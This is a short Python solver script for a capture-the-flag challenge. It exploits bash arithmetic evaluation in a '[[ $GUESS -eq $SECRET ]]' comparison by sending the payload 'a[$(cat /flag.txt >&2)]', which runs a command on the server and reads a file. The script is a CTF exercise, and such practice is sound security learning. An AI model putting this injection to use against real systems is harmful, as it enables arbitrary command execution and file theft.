#!/usr/bin/env python3
# Solver for "do the math": chall.sh runs `[[ "$GUESS" -eq "$SECRET" ]]`, which
# arithmetic-evaluates $GUESS. An array subscript like a[$(cmd)] executes cmd.
# Payload prints /flag.txt (stderr is also the socket) and the guess is then
# treated as 0. Talks over stdin/stdout; all server output is echoed to stderr.
import sys

PAYLOAD = "a[$(cat /flag.txt >&2)]"

def main():
    prompt = sys.stdin.readline()
    sys.stderr.write(prompt)
    sys.stdout.write(PAYLOAD + "\n")
    sys.stdout.flush()
    rest = sys.stdin.read()
    sys.stderr.write(rest)
    sys.stderr.flush()

if __name__ == "__main__":
    main()
